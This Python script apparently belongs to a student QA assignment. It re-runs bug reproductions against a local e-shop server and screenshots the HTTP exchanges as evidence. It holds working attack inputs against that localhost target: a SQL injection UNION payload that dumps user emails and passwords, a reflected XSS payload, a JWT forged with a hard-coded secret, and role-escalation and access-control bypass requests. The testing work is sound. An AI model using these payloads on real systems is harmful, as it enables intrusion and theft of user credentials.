"""
Re-executes the reproduction steps of every bug against the running SUT (http://localhost:3000),
renders the real request/response pairs into an HTML page and screenshots it with Playwright (Chrome).
Each request carries X-Student-Id: 23120317. Output: evidence/screenshots/<BUG-ID>.png
Run:  python scripts/capture_evidence.py
"""
import base64, datetime, hashlib, hmac, html, json, socket, sys, time, urllib.error, urllib.parse, urllib.request
from pathlib import Path
from playwright.sync_api import sync_playwright

BASE = "http://localhost:3000"
SID = "23120317"
OUT = Path("evidence/screenshots"); OUT.mkdir(parents=True, exist_ok=True)


def http(method, path, body=None, token=None, raw=None, headers=None, auth=None):
    h = {"X-Student-Id": SID}
    if body is not None: h["Content-Type"] = "application/json"
    if token: h["Authorization"] = "Bearer " + token
    if auth: h["Authorization"] = auth
    h.update(headers or {})
    data = raw.encode() if raw is not None else (json.dumps(body, ensure_ascii=False).encode() if body is not None else None)
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        r = urllib.request.urlopen(req); code, rh, txt = r.status, dict(r.headers), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        code, rh, txt = e.code, dict(e.headers), e.read().decode("utf-8", "replace")
    return {"method": method, "url": BASE + path, "reqh": h, "body": data.decode() if data else "", "code": code,
            "ctype": rh.get("Content-Type", ""), "resp": txt}


def j(x):
    try: return json.loads(x["resp"])
    except Exception: return None


def login(email, pw): return j(http("POST", "/api/login", {"email": email, "password": pw}))["token"]


def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def sign(payload, secret):
    h = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode()); p = b64u(json.dumps(payload).encode())
    return f"{h}.{p}." + b64u(hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest())


def order(token, state, admin, addr="227 Nguyen Van Cu"):
    oid = j(http("POST", "/api/checkout", {"total_amount": 200000, "shipping_address": addr}, token))["orderId"]
    for s in {"pending": [], "confirmed": ["confirmed"], "shipping": ["confirmed", "shipping"], "canceled": ["canceled"]}[state]:
        http("PUT", f"/api/admin/orders/{oid}/status", {"status": s}, admin)
    return oid


def status_of(oid, admin):
    return [o for o in j(http("GET", "/api/admin/orders", token=admin)) if o["id"] == oid][0]["status"]


def short(s, n=900): return s if len(s) <= n else s[:n] + f"\n... ({len(s)} bytes)"


def render(bug_id, title, steps, note):
    host = socket.gethostname(); now = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    blocks = []
    for i, (label, x) in enumerate(steps, 1):
        rq = f"{x['method']} {urllib.parse.unquote(x['url'])}\n" + "\n".join(f"{k}: {v[:60] + '...' if len(v) > 60 else v}" for k, v in x["reqh"].items())
        if x["body"]: rq += "\n\n" + short(x["body"], 300)
        col = "#e5534b" if x["code"] >= 500 else ("#d29922" if x["code"] >= 400 else "#57ab5a")
        blocks.append(f"""<div class=step><div class=lbl>Step {i}: {html.escape(label)}</div>
<div class=row><pre class=req>{html.escape(rq)}</pre>
<pre class=res><span style="color:{col};font-weight:bold">HTTP {x['code']}</span>  Content-Type: {html.escape(x['ctype'])}\n\n{html.escape(short(x['resp']))}</pre></div></div>""")
    page = f"""<!doctype html><meta charset=utf-8><style>
body{{background:#0d1117;color:#c9d1d9;font:13px Consolas,monospace;margin:16px;width:1240px}}
h1{{font:bold 17px Segoe UI,sans-serif;color:#fff;margin:0 0 4px}} .meta{{color:#8b949e;margin-bottom:10px}}
.step{{border:1px solid #30363d;border-radius:6px;margin:8px 0;padding:6px}} .lbl{{color:#58a6ff;margin-bottom:4px}}
.row{{display:flex;gap:8px}} pre{{margin:0;white-space:pre-wrap;word-break:break-all;flex:1;background:#161b22;padding:8px;border-radius:4px}}
.req{{max-width:520px}} .note{{background:#2d1b1b;border-left:4px solid #e5534b;padding:8px;margin-top:8px;color:#ffb3b3}}
</style><h1>{html.escape(bug_id)} - {html.escape(title)}</h1>
<div class=meta>Live reproduction against {BASE} | host: {host} | {now} | header X-Student-Id: {SID} | Nguyen Duc Phat</div>
{''.join(blocks)}<div class=note>{html.escape(note)}</div>"""
    p = OUT / f"{bug_id}.html"; p.write_text(page, encoding="utf-8")
    return p


def main():
    admin = login("admin@eshop.com", "Admin123!"); user = login("test@eshop.com", "Test1234!")
    pages = []
    # BUG-FR05-01
    pages.append(render("BUG-FR05-01", "SQL injection in search leaks users' e-mails and plaintext passwords", [
        ("normal search", http("GET", "/api/products?search=" + urllib.parse.quote("iPhone"))),
        ("UNION payload", http("GET", "/api/products?search=" + urllib.parse.quote("x' UNION SELECT id,email,password,role,name,id FROM users--")))],
        "Expected: 200 [] (keyword is literal text). Actual: rows of the users table (email in 'name', plaintext password in 'price'). SEC-05 + SEC-01 violated."))
    # BUG-FR05-02
    pages.append(render("BUG-FR05-02", "500 text/html DB error reflects the payload (reflected XSS)", [
        ("quote + HTML payload", http("GET", "/api/products?search=" + urllib.parse.quote("x' '<img src=x onerror=alert(1)>")))],
        "Expected: no 5xx, JSON. Actual: 500 text/html containing the raw SQLite error and the unescaped <img onerror> payload."))
    # BUG-FR05-03
    pages.append(render("BUG-FR05-03", "LIKE wildcard '%' is not escaped", [
        ("search=%", http("GET", "/api/products?search=%25"))], "Expected: [] (no product name contains '%'). Actual: every product."))
    # BUG-FR05-04
    s1 = http("POST", "/api/products", {"name": "QA05_HACK_EVIDENCE", "price": 1000, "description": "by normal user", "imageUrl": "", "category_id": 1}, user)
    pages.append(render("BUG-FR05-04", "Normal user creates a product (no admin check on POST /api/products)", [
        ("POST with USER token", s1), ("public search", http("GET", "/api/products?search=QA05_HACK_EVIDENCE"))],
        "Expected: 403 and product absent (FR-12). Actual: 200 'Product created' and the product is publicly listed."))
    # BUG-FR05-05
    pages.append(render("BUG-FR05-05", "Case-insensitive search works for ASCII but not Vietnamese", [
        ("IPHONE", http("GET", "/api/products?search=IPHONE")), ("BÀN PHÍM", http("GET", "/api/products?search=" + urllib.parse.quote("BÀN PHÍM")))],
        "Expected: 'BÀN PHÍM' finds 'Bàn phím cơ Keychron Q1' as 'IPHONE' finds 'iPhone'. Actual: []"))
    # BUG-FR10-01
    o = order(user, "shipping", admin)
    pages.append(render("BUG-FR10-01", "User cancels an order in 'shipping'", [
        ("precondition: order is shipping", http("GET", f"/api/orders/{o}")), ("user cancel", http("PUT", f"/api/orders/{o}/cancel", token=user)),
        ("read back", http("GET", f"/api/orders/{o}"))], "Expected: 400, status stays shipping (FR-10). Actual: 200 and status canceled."))
    # BUG-FR10-02
    o = order(user, "canceled", admin)
    pages.append(render("BUG-FR10-02", "canceled -> delivered accepted (final state violated)", [
        ("precondition: canceled", http("GET", f"/api/orders/{o}")), ("admin -> delivered", http("PUT", f"/api/admin/orders/{o}/status", {"status": "delivered"}, admin)),
        ("read back", http("GET", f"/api/orders/{o}"))], "Expected: 400 (canceled is a final state). Actual: 200, order delivered."))
    # BUG-FR10-03
    em = f"del_{int(time.time())}@hw06.test"; uid = j(http("POST", "/api/register", {"name": "Del", "email": em, "password": "Delete12!"}))["id"]
    tk = login(em, "Delete12!"); o = j(http("POST", "/api/checkout", {"total_amount": 1000, "shipping_address": "x"}, tk))["orderId"]
    d = http("DELETE", f"/api/admin/users/{uid}", token=admin)
    pages.append(render("BUG-FR10-03", "Deleted user's JWT still cancels orders", [
        ("admin deletes user", d), ("deleted user cancels", http("PUT", f"/api/orders/{o}/cancel", token=tk))],
        "Expected: 401/403 after the account is deleted. Actual: 200 Order canceled successfully."))
    # BUG-FR10-04
    em = f"esc_{int(time.time())}@hw06.test"; http("POST", "/api/register", {"name": "Esc", "email": em, "password": "Escal8te!"})
    t1 = login(em, "Escal8te!"); up = http("PUT", "/api/users/me", {"name": "Esc", "role": "admin"}, t1)
    lg = http("POST", "/api/login", {"email": em, "password": "Escal8te!"}); t2 = j(lg)["token"]
    o = order(t2, "pending", admin)
    pages.append(render("BUG-FR10-04", "role=admin accepted by PUT /api/users/me -> user controls orders", [
        ("profile update with role", up), ("re-login: role is admin", lg), ("self-confirm own order", http("PUT", f"/api/admin/orders/{o}/status", {"status": "confirmed"}, t2))],
        "Expected: role ignored (SEC-06) and 403 on admin API. Actual: token role=admin, order confirmed by its owner."))
    # BUG-FR10-05
    lg = http("POST", "/api/login", {"email": "test@eshop.com", "password": "Test1234!"}); tok = j(lg)["token"]
    payload = base64.urlsafe_b64decode(tok.split(".")[1] + "==").decode()
    lg["resp"] = lg["resp"][:200] + f"...\n\nDecoded JWT payload: {payload}"
    pages.append(render("BUG-FR10-05", "JWT has no exp claim (never expires)", [("login", lg)], "Expected: payload contains exp. Actual: only id, role, iat."))
    # BUG-FR10-06
    o = order(user, "pending", admin)
    pages.append(render("BUG-FR10-06", "Leading-zero id '0<id>' addresses order <id>", [
        (f"cancel /api/orders/0{o}/cancel", http("PUT", f"/api/orders/0{o}/cancel", token=user)), ("read back", http("GET", f"/api/orders/{o}"))],
        "Expected: 400/404 and order unchanged. Actual: 200, order canceled."))
    # BUG-FR18-01
    u2 = f"u2_{int(time.time())}@hw06.test"; http("POST", "/api/register", {"name": "Victim", "email": u2, "password": "Victim12!"})
    vt = login(u2, "Victim12!"); vo = order(vt, "pending", admin)
    pages.append(render("BUG-FR18-01", "Normal user lists all orders and cancels another user's order", [
        ("GET /api/admin/orders with USER token", http("GET", "/api/admin/orders", token=user)),
        ("PUT status of victim's order with USER token", http("PUT", f"/api/admin/orders/{vo}/status", {"status": "canceled"}, user)),
        ("read back", http("GET", f"/api/orders/{vo}"))], "Expected: 403 (SEC-03). Actual: 200 list of every order; victim's order canceled."))
    # BUG-FR18-02
    o = order(user, "pending", admin)
    pages.append(render("BUG-FR18-02", "No/malformed JSON body -> HTML error with stack trace", [
        ("no body, no Content-Type", http("PUT", f"/api/admin/orders/{o}/status", token=admin)),
        ("malformed JSON", http("PUT", f"/api/admin/orders/{o}/status", token=admin, raw="{status: confirmed", headers={"Content-Type": "application/json"}))],
        "Expected: 400 JSON {error}. Actual: 500/400 text/html with stack trace and absolute server paths."))
    # BUG-FR18-03
    forged = sign({"id": 424242, "role": "admin", "iat": int(time.time())}, "super_secret_key_that_should_not_be_here")
    pages.append(render("BUG-FR18-03", "Admin token forged with the secret hard-coded in the public repo", [
        ("GET /api/admin/orders with forged token (user 424242 does not exist)", http("GET", "/api/admin/orders", token=forged))],
        "Expected: 401/403. Actual: 200 with all orders. Secret 'super_secret_key_that_should_not_be_here' is in backend/server.js (CWE-798)."))
    # BUG-FR18-04
    pages.append(render("BUG-FR18-04", "'Basic <JWT>' accepted as Bearer", [
        ("Authorization: Basic <admin JWT>", http("GET", "/api/admin/orders", auth="Basic " + admin))], "Expected: 401. Actual: 200 with all orders."))

    with sync_playwright() as p:
        b = p.chromium.launch(channel="chrome"); pg = b.new_page(viewport={"width": 1280, "height": 400})
        for f in pages:
            pg.goto(f.resolve().as_uri()); pg.screenshot(path=str(f.with_suffix(".png")), full_page=True); f.unlink()
            print("saved", f.with_suffix(".png"))
        b.close()


if __name__ == "__main__":
    sys.exit(main())
